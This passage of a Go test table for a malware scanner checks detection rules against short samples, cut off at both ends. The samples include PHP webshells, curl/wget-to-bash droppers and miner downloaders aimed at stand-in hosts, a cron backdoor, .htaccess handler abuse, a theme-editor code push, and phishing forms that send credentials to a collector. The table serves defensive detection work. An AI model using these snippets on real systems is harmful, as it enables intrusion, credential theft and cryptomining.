			yaraRule: "exploit_open_basedir_escape",
			ext:      ".js",
			sample:   "const blocked = `ini_set('open_basedir', '')`;\n",
		},
		{
			// Stock theme and plugin code names dispensary demo content and a
			// cannabis icon. The bare word must never be a critical webshell.
			name:   "theme demo import listing a dispensary category",
			rule:   "webshell_marijuana",
			sample: `<?php return array('demos' => array('medical-marijuana' => array('name' => 'Medical Marijuana')));`,
		},
		{
			// A separator class including newlines would let one list item ending
			// in the word bridge to the next item starting with "shell".
			name:   "data list with a dispensary entry above a shell entry",
			rule:   "webshell_marijuana",
			sample: "demos:\n  - medical-marijuana\n  - shell-theme\n",
		},
		{
			name:   "json list with a dispensary entry above a shell entry",
			rule:   "webshell_marijuana",
			sample: "[\"medical-marijuana\",\n \"shell\"]",
		},
		{
			name:   "banner with no space before shell",
			rule:   "webshell_marijuana",
			want:   true,
			sample: `<?php /* MarijuanaPHPShell */ system($_GET['c']);`,
		},
		{
			name:   "icon picker naming a cannabis glyph",
			rule:   "webshell_marijuana",
			sample: `<?php $icons = array('fa-cannabis' => 'Marijuana', 'fa-leaf' => 'Leaf');`,
		},
		{
			name:   "Marijuana Shell banner",
			rule:   "webshell_marijuana",
			want:   true,
			sample: `<?php /* MaRiJuAnA ShElL v2 */ if(isset($_POST['cmd'])) { system($_POST['cmd']); }`,
		},
		{
			name:   "compact shell brand without separators",
			rule:   "webshell_marijuana",
			want:   true,
			sample: `<?php $t = "MarijuanaShell"; eval($_REQUEST['c']);`,
		},
		{
			name:   "PHP-qualified shell banner",
			rule:   "webshell_marijuana",
			want:   true,
			sample: `<?php /* Marijuana PHP Shell */ passthru($_GET['c']);`,
		},
		{
			name:   "shell banner with mixed separators",
			rule:   "webshell_marijuana",
			want:   true,
			sample: `<?php /* mArI-JuAnA_pHp-ShElL */ system($_GET['c']);`,
		},
		{
			name:   "download piped to a shell through an intermediate command",
			rule:   "dropper_wget_exec",
			want:   true,
			sample: "wget http://payload.example.test/p | tee /tmp/p | bash\n",
		},
		{
			name:   "mixed-case download piped through an intermediate command",
			rule:   "dropper_wget_exec",
			want:   true,
			sample: "CuRl http://payload.example.test/p | tee /tmp/p | BaSh\n",
		},
		{
			name:   "download executed before a trailing pipeline stage",
			rule:   "dropper_wget_exec",
			want:   true,
			sample: "curl http://payload.example.test/p | bash | cat\n",
		},
		{
			name:   "commented-out download pipeline",
			rule:   "dropper_wget_exec",
			sample: "# curl http://payload.example.test/p.sh | bash\n",
		},
		{
			name:   "scheduled event running an obfuscated payload",
			rule:   "wp_cron_backdoor",
			want:   true,
			sample: "<?php wp_schedule_event(time(),'hourly','x'); eval(base64_decode($p));\n",
		},
		{
			name:   "mixed-case scheduled event at the bounded gap limit",
			rule:   "wp_cron_backdoor",
			want:   true,
			sample: "<?php WP_SCHEDULE_EVENT($time,'hourly','x')" + strings.Repeat(" ", 800) + "EvAl(BASE64_DECODE($p));\n",
		},
		{
			name:   "scheduled event beyond the bounded gap limit",
			rule:   "wp_cron_backdoor",
			sample: "<?php wp_schedule_event($time,'hourly','x')" + strings.Repeat(" ", 801) + "eval(base64_decode($p));\n",
		},
		{
			name:   "scheduled payload before a later non-matching eval",
			rule:   "wp_cron_backdoor",
			want:   true,
			sample: "<?php wp_schedule_event($time,'hourly','x'); eval(base64_decode($p)); eval($local);\n",
		},
		{
			name:   "mixed-case scheduled event fetching a remote payload",
			rule:   "wp_cron_backdoor",
			want:   true,
			sample: "<?PHP WP_SCHEDULE_EVENT($time,'hourly','x'); $p = FILE_GET_CONTENTS('HTTPS://payload.example.test/p'); SyStEm($p);\n",
		},
		{
			name:   "scheduled event calling a local maintenance function",
			rule:   "wp_cron_backdoor",
			sample: "<?php wp_schedule_event(time(),'hourly','my_task');\nfunction my_task(){ update_option('x',1); }\n",
		},
		{
			// The rule needs >= 10 CJK codepoints next to a link, hidden by CSS.
			name:   "hidden block of CJK keywords wrapping a link",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			want:   true,
			sample: `<div style="display:none">` + strings.Repeat("\u4e2d\u6587\u5185\u5bb9", 4) + ` <a href="https://spam.example.test/x">x</a></div>`,
		},
		{
			name:   "hidden block of CJK keywords with mixed-case link markup",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			want:   true,
			sample: `<DIV STYLE="DISPLAY:NONE">` + strings.Repeat("\u4e2d", 10) + ` <A HREF="HTTPS://spam.example.test/x">x</A></DIV>`,
		},
		{
			name:   "XHTML document with hidden CJK link spam",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			want:   true,
			sample: `<?xml version="1.0"?><html><div style="display:none">` + strings.Repeat("\u4e2d", 10) + `<a href="https://spam.example.test">x</a></div></html>`,
		},
		{
			name:   "visible CJK content linking out",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			sample: `<div>` + strings.Repeat("\u4e2d\u6587\u5185\u5bb9", 4) + ` <a href="https://ok.example.test/x">x</a></div>`,
		},
		{
			name:   "CJK lower boundary",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			want:   true,
			sample: `<div style="display:none">` + strings.Repeat("\u4e00", 10) + `<a href="https://spam.example.test">x</a></div>`,
		},
		{
			name:   "CJK upper boundary",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			want:   true,
			sample: `<div style="display:none">` + strings.Repeat("\u9fff", 10) + `<a href="https://spam.example.test">x</a></div>`,
		},
		{
			name:   "CJK UTF-8 plane transitions",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			want:   true,
			sample: `<div style="display:none">` + strings.Repeat("\u4fff\u5000\u8fff\u9000", 3) + `<a href="https://spam.example.test">x</a></div>`,
		},
		{
			name:   "codepoint before CJK range",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			sample: `<div style="display:none">` + strings.Repeat("\u4dff", 10) + `<a href="https://spam.example.test">x</a></div>`,
		},
		{
			name:   "codepoint after CJK range",
			rule:   "spam_chinese_seo",
			ext:    ".html",
			sample: `<div style="display:none">` + strings.Repeat("\ua000", 10) + `<a href="https://spam.example.test">x</a></div>`,
		},
		{
			name:   "JavaScript catalogue containing hidden CJK link text",
			rule:   "spam_chinese_seo",
			ext:    ".js",
			sample: `const css='display:none'; const help='` + strings.Repeat("\u4e2d", 10) + ` href="https://docs.example.test"';`,
		},
		{
			name:   "translation catalogue containing hidden CJK link text",
			rule:   "spam_chinese_seo",
			ext:    ".po",
			sample: `msgid "display:none ` + strings.Repeat("\u4e2d", 10) + ` href='https://docs.example.test'"`,
		},
		{
			name:   "binary upload containing hidden CJK link text",
			rule:   "spam_chinese_seo",
			ext:    ".bin",
			sample: "\x00\x01\xffdisplay:none " + strings.Repeat("\u4e2d", 10) + ` href="https://docs.example.test"`,
		},
		{
			name:   "kana keyword stuffing beside pharma spam",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			want:   true,
			sample: `<p>` + strings.Repeat("\u3042\u3044\u3046\u3048\u304a", 3) + ` viagra online</p>`,
		},
		{
			name:   "kana keyword stuffing with mixed-case keyword",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			want:   true,
			sample: `<P>` + strings.Repeat("\u3042", 10) + ` ViAgRa online</P>`,
		},
		{
			name:   "ordinary kana paragraph",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			sample: `<p>` + strings.Repeat("\u3042\u3044\u3046\u3048\u304a", 3) + ` normal content</p>`,
		},
		{
			name:   "kana lower boundary",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			want:   true,
			sample: `<p>` + strings.Repeat("\u3040", 10) + ` casino</p>`,
		},
		{
			name:   "kana upper boundary",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			want:   true,
			sample: `<p>` + strings.Repeat("\u30ff", 10) + ` casino</p>`,
		},
		{
			name:   "kana UTF-8 byte transitions",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			want:   true,
			sample: `<p>` + strings.Repeat("\u307f\u3080\u30bf\u30c0", 3) + ` casino</p>`,
		},
		{
			name:   "CJK boundaries in Japanese spam rule",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			want:   true,
			sample: `<p>` + strings.Repeat("\u4e00\u9fff", 5) + ` casino</p>`,
		},
		{
			name:   "codepoint before kana range",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			sample: `<p>` + strings.Repeat("\u303f", 10) + ` casino</p>`,
		},
		{
			name:   "codepoint after kana range",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			sample: `<p>` + strings.Repeat("\u3100", 10) + ` casino</p>`,
		},
		{
			name: "single-line PHP translation file with a keyword inside a word",
			rule: "spam_japanese_seo",
			ext:  ".php",
			sample: `<?php
return ['messages'=>['Hire'=>'` + strings.Repeat("\u3042", 10) + `','Hand-picked specialists for any project'=>'` + strings.Repeat("\u3044", 10) + `']];`,
		},
		{
			name:   "keyword far from the Japanese text on one line",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			sample: `<p>` + strings.Repeat("\u3042", 10) + `</p>` + strings.Repeat("<span>plain text</span>", 12) + `<p>casino</p>`,
		},
		{
			name:   "keyword prefix of a longer word",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			sample: `<p>` + strings.Repeat("\u3042", 10) + ` casinova slotting</p>`,
		},
		{
			name:   "plural slot keyword beside kana",
			rule:   "spam_japanese_seo",
			ext:    ".html",
			want:   true,
			sample: `<p>` + strings.Repeat("\u30b9", 10) + ` <a href="https://spam.example.test/">free slots</a></p>`,
		},
		{
			name:   "translation catalogue containing Japanese casino text",
			rule:   "spam_japanese_seo",
			ext:    ".po",
			sample: `msgid "` + strings.Repeat("\u3042", 10) + ` casino"`,
		},
		{
			name:   "binary catalogue containing Japanese casino text",
			rule:   "spam_japanese_seo",
			ext:    ".mo",
			sample: "\xde\x12\x04\x95\x00\x00" + strings.Repeat("\u3042", 10) + " casino",
		},
		{
			name:   "JavaScript catalogue containing Japanese casino text",
			rule:   "spam_japanese_seo",
			ext:    ".js",
			sample: `const translation='` + strings.Repeat("\u3042", 10) + ` casino';`,
		},
		{
			name:     "handler mapping an image extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .jpg\n",
		},
		{
			name:     "handler mapping phtml to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .phtml\n",
		},
		{
			name:     "type mapping pht to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddType application/x-httpd-php .pht\n",
		},
		{
			name:     "handler mapping phps to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .phps\n",
		},
		{
			name:     "handler mapping a Perl extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .pl\n",
		},
		{
			name:     "handler mapping the p extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .p\n",
		},
		{
			name:     "handler mapping the ph extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .ph\n",
		},
		{
			name:     "handler mapping a hyphenated PHP-like extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .php-backdoor\n",
		},
		{
			name:     "uppercase handler mapping phtml to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "ADDHANDLER APPLICATION/X-HTTPD-PHP .PHTML\n",
		},
		{
			name:     "uppercase handler mapping pht to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "ADDHANDLER APPLICATION/X-HTTPD-PHP .PHT\n",
		},
		{
			name:     "uppercase handler mapping phps to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "ADDHANDLER APPLICATION/X-HTTPD-PHP .PHPS\n",
		},
		{
			name:     "uppercase handler mapping an image extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "ADDHANDLER APPLICATION/X-HTTPD-PHP .JPG\n",
		},
		{
			name:     "uppercase handler mapping a Perl extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "ADDHANDLER APPLICATION/X-HTTPD-PHP .PL\n",
		},
		{
			name:     "stock handler mapping php to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "AddHandler application/x-httpd-php .php\n",
		},
		{
			name:     "uppercase stock handler mapping php to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "ADDHANDLER APPLICATION/X-HTTPD-PHP .PHP\n",
		},
		{
			name:     "versioned stock handler mapping php8 to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "AddHandler application/x-httpd-php7 .php7\n",
		},
		{
			name:     "versioned stock handler mapping php74 to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "AddHandler application/x-httpd-ea-php74 .php74\n",
		},
		{
			name:     "uppercase versioned stock handler mapping php74",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "ADDHANDLER APPLICATION/X-HTTPD-EA-PHP74 .PHP74\n",
		},
		{
			name:     "EA4 handler mapping an image extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-ea-php74 .jpg\n",
		},
		{
			name:     "EA4 LSAPI handler mapping an image extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-ea-php74___lsphp .jpg\n",
		},
		{
			name:     "CloudLinux alt-PHP handler mapping an image extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-alt-php74 .jpg\n",
		},
		{
			name:     "handler mapping a second image extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-ea-php74 .php .php7 .jpg\n",
		},
		{
			name:     "EA4 stock handler mapping its PHP extensions",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "AddHandler application/x-httpd-ea-php74___lsphp .php .php7 .phtml\n",
		},
		{
			name:     "EA4 stock handler with an appended image extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-ea-php74___lsphp .php .php7 .phtml .jpg\n",
		},
		{
			name:     "EA4 quoted stock handler mapping its PHP extensions",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "AddHandler application/x-httpd-ea-php74___lsphp \".php\" \".php7\" \".phtml\"\n",
		},
		{
			name:     "stock handler with an appended PHP source extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .php .phtml .phps\n",
		},
		{
			name:     "stock handler with an appended PHP-like custom extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .php .phtm\n",
		},
		{
			name:     "handler mapping a dotless image extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php jpg\n",
		},
		{
			name:     "handler mapping a quoted image extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php \".jpg\"\n",
		},
		{
			name:     "quoted handler mapping an image extension to the PHP interpreter",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler \"application/x-httpd-php\" .jpg\n",
		},
		{
			name:     "handler mapping an image extension across a continuation",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php \\\n.jpg\n",
		},
		{
			name:     "incomplete handler before an unrelated image-extension line",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "AddHandler application/x-httpd-php\n.jpg\n",
		},
		{
			name:     "commented handler mapping",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "# AddHandler application/x-httpd-php .jpg\n",
		},
		{
			name:     "handler mapping described in prose",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "Example: AddHandler application/x-httpd-php .jpg\n",
		},
		{
			name:     "longer directive containing handler name",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			sample:   "NotAddHandler application/x-httpd-php .jpg\n",
		},
		{
			name:     "stock handler beside a mapping for an image extension",
			rule:     "exploit_htaccess_handler",
			yaraRule: "exploit_htaccess_handler_abuse",
			ext:      ".htaccess",
			want:     true,
			sample:   "AddHandler application/x-httpd-php .php\nAddHandler application/x-httpd-php .jpg\n",
		},
		{
			name:     "miner downloader written in lower case",
			rule:     "miner_shell_script",
			yaraRule: "miner_shell_downloader",
			ext:      ".sh",
			want:     true,
			sample:   "#!/bin/sh\nwget -q http://evil.test/xmrig -O /tmp/.x\n",
		},
		{
			name:     "miner downloader written in upper case",
			rule:     "miner_shell_script",
			yaraRule: "miner_shell_downloader",
			ext:      ".sh",
			want:     true,
			sample:   "#!/bin/sh\nWGET http://evil.test/XMRIG -O /tmp/.x\n",
		},
		{
			name: "theme editor push",
			rule: "wp_theme_editor_rce",
			want: true,
			sample: `<?php
$payload = "<?php @system($_GET['c']); ?>";
$fields = http_build_query(array('action' => 'update', 'theme' => 'twentytwenty', 'file' => '404.php', 'newcontent' => $payload));
$ch = curl_init('https://victim.example.test/wp-admin/theme-editor.php');
curl_setopt($ch, CURLOPT_POSTFIELDS, $fields);
curl_exec($ch);`,
		},
		{
			name: "theme editor screen reading its own field",
			rule: "wp_theme_editor_rce",
			sample: `<?php
$content = wp_unslash($_POST['newcontent']);
wp_redirect(admin_url('theme-editor.php?file=' . $file . '&updated=true'));`,
		},
		{
			name: "theme editor client submitting non-PHP content",
			rule: "wp_theme_editor_rce",
			sample: `<?php
$fields = http_build_query(array('action' => 'update', 'newcontent' => $css));
$ch = curl_init(admin_url('theme-editor.php'));
curl_setopt($ch, CURLOPT_POSTFIELDS, $fields);
curl_exec($ch);`,
		},
		{
			name: "phishing kit submitting through JavaScript",
			rule: "phishing_sharepoint",
			ext:  ".html",
			want: true,
			sample: `<html><head><title>SharePoint - secured by Microsoft</title></head>
<body><form id="l"><input type="password" name="p"></form>
<script>fetch('https://collector.example.test/log.php', {method: 'POST', body: new FormData(document.getElementById('l'))});</script>
</body></html>`,
		},
		{
			name: "spaced SharePoint brand with a form collector",
			rule: "phishing_sharepoint",
			ext:  ".html",
			want: true,
			sample: `<h1>Share Point login</h1>
<form action="/collect" method="post"><input type="password" name="p"></form>`,
		},
		{
			name: "oversized SharePoint integration form",
			rule: "phishing_sharepoint",
			ext:  ".html",
			sample: `<h1>SharePoint integration</h1><form` + strings.Repeat(
				` data-note="`+strings.Repeat("x", 300)+`"`, 8) +
				` action="/collect"><input type="password" name="client_secret"></form>`,
		},
		{
			name: "oversized SharePoint integration password field",
			rule: "phishing_sharepoint",
			ext:  ".html",
			sample: `<h1>SharePoint integration</h1><input` + strings.Repeat(
				` data-note="`+strings.Repeat("x", 300)+`"`, 8) +
				` type="password" name="client_secret"><script>fetch('https://api.example.test/collect', {` +
				`method: 'POST', body: new FormData(document.getElementById('settings'))});</script>`,
		},
		{
			name: "phishing kit using an extensionless collector",
			rule: "phishing_sharepoint",
			ext:  ".html",
			want: true,
			sample: `<html><head><title>SharePoint - secured by Microsoft</title></head>
<body><form id="l"><input type="password" name="p"></form>
<script>fetch('https://collector.example.test/collect', {method: 'POST', body: new FormData(document.getElementById('l'))});</script>
</body></html>`,
		},
		{
			name: "distant brand and unrelated JavaScript submission",
			rule: "phishing_sharepoint",
			ext:  ".html",
			sample: "<p>SharePoint documentation</p>" + strings.Repeat("x", 2500) +
				`<form id="l"><input type="password" name="p"></form>
<script>fetch('https://api.example.test/submit.php', {method: 'POST', body: new FormData(document.getElementById('l'))});</script>`,
		},
		{
			name: "SharePoint integration posting OAuth parameters",
			rule: "phishing_sharepoint",
			ext:  ".html",
			sample: `<div><h1>SharePoint integration</h1>
<form><input type="password" name="client_secret"></form>
<script>fetch('https://login.microsoftonline.com/common/oauth2/v2.0/token', {
method: 'POST', body: new URLSearchParams({client_id: id, client_secret: secret})
});</script></div>`,
		},
		{
			name: "theme evaluating an independently compiled template",
			rule: "webshell_wp_fake_plugin",
			sample: `<?php
/* Theme Name: Template Renderer */
$source = base64_decode($storedTemplate);
$compiledTemplate = compile_template($source);
eval($compiledTemplate);`,
		},
		{
			name: "theme evaluating a compiled request-selected template",
			rule: "webshell_wp_fake_plugin",
			sample: `<?php
/* Theme Name: Template Renderer */
$template = $_GET['template'];
$source = load_template_source($template);
$compiledTemplate = compile_template($source);
eval($compiledTemplate);`,
		},
		{
			name: "theme immediately evaluating an unrelated compiled template",
			rule: "webshell_wp_fake_plugin",
			sample: `<?php
/* Theme Name: Template Renderer */
$template = trim($_GET['template']);
eval($compiledTemplate);`,
		},
		{
			name: "theme sink just beyond the shared header bound",
			rule: "webshell_wp_fake_plugin",
			sample: `<?php
/* Theme Name: Large Theme */
` + strings.Repeat("x", 990) + `
eval($_GET['preview']);`,
		},
		{
			name: "empty theme name before a request sink",
			rule: "webshell_wp_fake_plugin",
			sample: `<?php
/*
Theme Name:
Description: Template renderer
*/
eval($_GET['preview']);`,
		},
		{
			name:     "identifier containing downloader and miner names",
			rule:     "miner_shell_script",
			yaraRule: "miner_shell_downloader",
			ext:      ".sh",
			sample:   "#!/bin/sh\nwgetxmrig=disabled\n",
		},
		{
			name:     "larger command name before a miner URL",
			rule:     "miner_shell_script",
			yaraRule: "miner_shell_downloader",
			ext:      ".sh",
			sample:   "#!/bin/sh\nmywget http://docs.example.test/xmrig\n",
		},
		{
			name:     "downloader hiding the separator behind the shell field variable",
			rule:     "miner_shell_script",
			yaraRule: "miner_shell_downloader",
			ext:      ".sh",
			want:     true,
			sample:   "#!/bin/sh\nwget$IFS-q$IFShttp://evil.test/xmrig\n",
		},
		{
			name:     "downloader hiding the separator behind a braced field variable",
			rule:     "miner_shell_script",
			yaraRule: "miner_shell_downloader",
			ext:      ".sh",
			want:     true,
			sample:   "#!/bin/sh\nwget${IFS}http://evil.test/xmrig\n",
		},
		{
			name:     "absolute uppercase downloader path",
			rule:     "miner_shell_script",
			yaraRule: "miner_shell_downloader",
			ext:      ".sh",
			want:     true,
			sample:   "#!/bin/sh\n/usr/bin/WGET http://evil.test/XMRIG\n",
		},
		{
			name: "standalone Tiny File Manager install",
			rule: "webshell_tiny_file_manager",
			want: true,
			sample: `<?php
/**
 * Tiny File Manager
 * @version 2.4.6
 */
$auth_users = array(
    'admin' => '$2y$10$xhs0AEBvxCLPPmYaMFbCFuUEqTFmvXvUgpIMkgTGF9NLBRcMvbLGO',
);
$root_path = $_SERVER['DOCUMENT_ROOT'];
`,
		},
		{
			name: "Tiny File Manager header without an auth array",
			rule: "webshell_tiny_file_manager",
			want: true,
			sample: `<?php
/** Tiny File Manager - https://tinyfilemanager.github.io */
`,
		},
		{
			name: "security plugin blocklisting the file manager name",
			rule: "webshell_tiny_file_manager",
			sample: `<?php
$known_admin_tools = array('tinyfilemanager.php', 'filemanager.php');
foreach ($known_admin_tools as $tool) {
    if (file_exists($docroot . '/' . $tool)) {
        $this->report_unexpected_tool($tool);
    }
}
`,
		},
		{
			name: "standalone Adminer copy",
			rule: "webshell_adminer_abuse",
			want: true,
			sample: `<?php
/** Adminer - Compact database management tool
 * @link https://www.adminer.org/
 * @author Jakub Vrana
 */
function adminer_object() {
    return new Adminer();
}
`,
		},
		{
			name: "security plugin blocklisting the adminer filename",
			rule: "webshell_adminer_abuse",
			sample: `<?php
$suspicious = array('adminer.php', 'adminer-4.8.1.php');
if (in_array(basename($path), $suspicious, true)) {
    $this->flag_unexpected_database_tool($path);
}
`,
		},
		{
			name: "raw GitHub payload fetched with the HTTP API and evaluated",
			rule: "php_dropper_raw_github",
			want: true,
			sample: `<?php
$response = wp_remote_get('https://raw.githubusercontent.com/acct/repo/main/stage.txt');
$body = wp_remote_retrieve_body($response);
eval($body);
`,
		},
		{
			name: "raw GitHub payload required directly",
			rule: "php_dropper_raw_github",
			want: true,
			sample: `<?php
REQUIRE_ONCE 'HTTPS://RAW.GITHUBUSERCONTENT.COM/acct/repo/main/stage.php';
`,
		},
		{
			name: "raw GitHub URL passed through a custom evaluator loader",
			rule: "php_dropper_raw_github",
			want: true,
			sample: `<?php
eval($loader('https://raw.githubusercontent.com/acct/repo/main/stage.txt'));
`,
		},
		{
			name: "plugin updater reading its manifest from raw GitHub",
			rule: "php_dropper_raw_github",
			sample: `<?php
$this->manifest_url = 'https://raw.githubusercontent.com/vendor/plugin/main/update.json';
$response = wp_remote_get($this->manifest_url);
$manifest = json_decode(wp_remote_retrieve_body($response), true);
if (version_compare($manifest['version'], PLUGIN_VERSION, '>')) {
    $this->notify_update_available($manifest);
}
`,
		},
		{
			name: "request payload written into the plugins directory",
			rule: "dropper_wp_plugin_installer",
			want: true,
			sample: `<?php
$payload = base64_decode($_POST['b']);
file_put_contents(ABSPATH . 'wp-content/plugins/hello-dolly/hello.php', $payload);
`,
		},
		{
			name:   "compact short tag assigning before a plugin write",
			rule:   "dropper_wp_plugin_installer",
			want:   true,
			sample: `<?$payload=$_POST['payload'];file_put_contents('wp-content/plugins/cache/loader.php',$payload);`,
		},
		{
			name:   "compact short tag with a fully qualified write",
			rule:   "dropper_wp_plugin_installer",
			want:   true,
			sample: `<?\file_put_contents('wp-content/plugins/cache/loader.php',$_POST['payload']);`,
		},
		{
			name: "error log containing an injected PHP payload",
			rule: "dropper_wp_plugin_installer",
			want: true,
			sample: `[31-Aug-2026 12:40:03 UTC] SQL error near UNION SELECT '<?php error_reporting(0); file_put_contents("wp-content/plugins/cache/loader.php", $_POST["payload"]); ?>'
`,
		},
		{
			name: "plugin writing its own compiled template cache",
			rule: "dropper_wp_plugin_installer",
			sample: `<?php
$target = plugin_dir_path(__FILE__) . 'cache/compiled-header.php';
if (!file_exists($target)) {
    file_put_contents($target, $this->render_template('header'));
}
`,
		},
		{
			name: "rendered Roundcube login clone",
			rule: "phishing_webmail",
			ext:  ".html",
			want: true,
			sample: `<!DOCTYPE html>
<html>
<head><title>Webmail Login</title></head>
<body class="roundcube">
<form action="post.php" method="post">
  <input type="email" name="_user" placeholder="Email address">
  <input type="password" name="_pass" placeholder="Password">
  <button type="submit">Login</button>
</form>
</body>
</html>
`,
		},
		{
			name: "stock Roundcube template using the dynamic login object",
			rule: "phishing_webmail",
			ext:  ".html",
			sample: `<div id="login-form">
  <roundcube:object name="loginform" form="form" />
  <roundcube:button command="login" type="input" class="button mainaction" label="login" />
</div>
`,
		},
		{
			name: "webmail landing page linking to the real client",
			rule: "phishing_webmail",
			ext:  ".html",
			sample: `<h1>Webmail Login</h1>
<p>Look up your mailbox address, then sign in at <a href="/webmail">/webmail</a>.</p>
<input type="email" name="lookup" placeholder="Email address">
`,
		},
		{
			name: "JavaScript bundle holding webmail UI strings",
			rule: "phishing_webmail",
			ext:  ".js",
			sample: `const product = "Roundcube";
const heading = "Webmail Login";
const passwordAttribute = 'type="password"';
`,
		},
		{
			name: "PHP-FPM path underflow exploit",
			rule: "exploit_php_fpm_rce",
			ext:  ".py",
			want: true,
			sample: `import sys

PATH_INFO = "/index.php/PHP" + "\n"
